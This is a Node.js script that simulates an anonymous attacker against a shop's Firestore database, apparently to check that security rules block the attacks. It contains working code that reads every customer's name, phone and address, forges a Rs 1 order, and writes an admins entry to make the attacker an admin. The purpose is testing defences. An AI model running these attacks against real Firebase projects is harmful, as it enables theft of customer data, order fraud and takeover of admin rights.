// =============================================================================
// attack.mjs — adversary simulation against Nana Herbiotics' Firestore.
//
// Capability used: ONLY the public Firebase web config from .env — i.e. exactly
// what any visitor gets by viewing the site's JavaScript bundle. No secrets, no
// admin SDK, no service account. This is an anonymous outsider.
//
// Run it once while the VULNERABLE rules are deployed  -> attacks succeed.
// Deploy the SECURE rules, run it again (unchanged)     -> attacks are blocked.
//
//   node scripts/attack.mjs
// =============================================================================
import {
  collection, getDocs, addDoc, doc, setDoc, getDoc, serverTimestamp,
} from 'firebase/firestore'
import { signInAnonymously } from 'firebase/auth'
import { db, auth, PROJECT, C, ok, bad, pkr } from './_config.mjs'

const line = () => console.log(C.dim + '─'.repeat(70) + C.reset)
const isDenied = (e) => e?.code === 'permission-denied' || /permission/i.test(e?.message || '')
const results = []

function verdict(name, blocked, detail) {
  results.push({ name, blocked })
  const tag = blocked ? ok('  ✔ BLOCKED  ') : bad('  ✘ VULNERABLE')
  console.log(`${tag}  ${name}`)
  if (detail) console.log('     ' + detail.split('\n').join('\n     '))
}

// --- A1: read every customer's personal data --------------------------------
async function a1_exfiltratePII() {
  console.log(`\n${C.bold}A1 · Customer data exfiltration${C.reset}  (confidentiality)`)
  try {
    const snap = await getDocs(collection(db, 'orders'))
    const rows = snap.docs.map((d) => d.data())
    const preview = rows.slice(0, 3)
      .map((o) => `${o.customerName}  ${o.customerPhone}  ${o.city} — ${o.address}`)
      .join('\n')
    verdict('Read entire orders collection (names, phones, addresses)', false,
      `Pulled ${bad(rows.length + ' orders')} with full PII. Sample:\n${preview}`)
  } catch (e) {
    if (isDenied(e)) verdict('Read entire orders collection (names, phones, addresses)', true,
      'Firestore returned permission-denied. No customer data readable.')
    else throw e
  }
}

// --- A2: forge an underpriced order -----------------------------------------
async function a2_forgeOrder() {
  console.log(`\n${C.bold}A2 · Order forgery / price tampering${C.reset}  (integrity)`)
  const realPrice = 1599
  const forged = {
    customerName: 'Mr Attacker', customerPhone: '03000000000', customerEmail: 'a@a.com',
    city: 'Nowhere', address: 'Pay-on-delivery, please',
    notes: 'tampered', items: [{ id: 'herbal-shampoo', name: 'Herbal Shampoo', qty: 1, price: 1 }],
    subtotal: 1, delivery: 0, total: 1, createdAt: serverTimestamp(),
  }
  try {
    const ref = await addDoc(collection(db, 'orders'), forged)
    verdict('Record Rs 1,599 of goods as a Rs 1 order', false,
      `Stored as ${bad('/orders/' + ref.id)}. The shop would ship ${pkr(realPrice)} of product for ${pkr(1)}.`)
  } catch (e) {
    if (isDenied(e)) verdict('Record Rs 1,599 of goods as a Rs 1 order', true,
      'Rejected: the rules re-priced the item against the catalogue and the totals did not match.')
    else throw e
  }
}

// --- A3: self-escalate to admin ---------------------------------------------
async function a3_privilegeEscalation() {
  console.log(`\n${C.bold}A3 · Privilege escalation to admin${C.reset}  (authorization)`)
  let uid = 'attacker-demo-uid'
  try {
    const cred = await signInAnonymously(auth)
    uid = cred.user.uid
  } catch {
    console.log('     (anonymous auth disabled — attempting an unauthenticated write instead)')
  }
  try {
    await setDoc(doc(db, 'admins', uid), { grantedBy: 'self', note: 'pwned' })
    // Confirm it stuck.
    const back = await getDoc(doc(db, 'admins', uid))
    verdict('Write admins/<my-uid> to become an admin', !back.exists(),
      back.exists()
        ? `admins/${uid} now exists — this account can read every order and manage the catalogue.`
        : 'Write appeared to succeed but the doc is not readable back.')
  } catch (e) {
    if (isDenied(e)) verdict('Write admins/<my-uid> to become an admin', true,
      'Rejected: the admins collection is not client-writable.')
    else throw e
  }
}

async function main() {
  line()
  console.log(`${C.bold}Attacking project:${C.reset} ${C.cyan}${PROJECT}${C.reset}`)
  console.log(`${C.dim}Capability: public web config only (an anonymous visitor).${C.reset}`)
  line()

  await a1_exfiltratePII()
  await a2_forgeOrder()
  await a3_privilegeEscalation()

  line()
  const blocked = results.filter((r) => r.blocked).length
  const total = results.length
  const allBlocked = blocked === total
  console.log(`${C.bold}Summary:${C.reset} ${blocked}/${total} attacks blocked`)
  console.log(
    allBlocked
      ? ok('ALL ATTACKS BLOCKED — the secure rules hold. ✔')
      : bad(`${total - blocked}/${total} attacks SUCCEEDED — the database is exposed. ✘`),
  )
  line()
  process.exit(0)
}
main().catch((e) => { console.error('\nUnexpected error:', e); process.exit(1) })
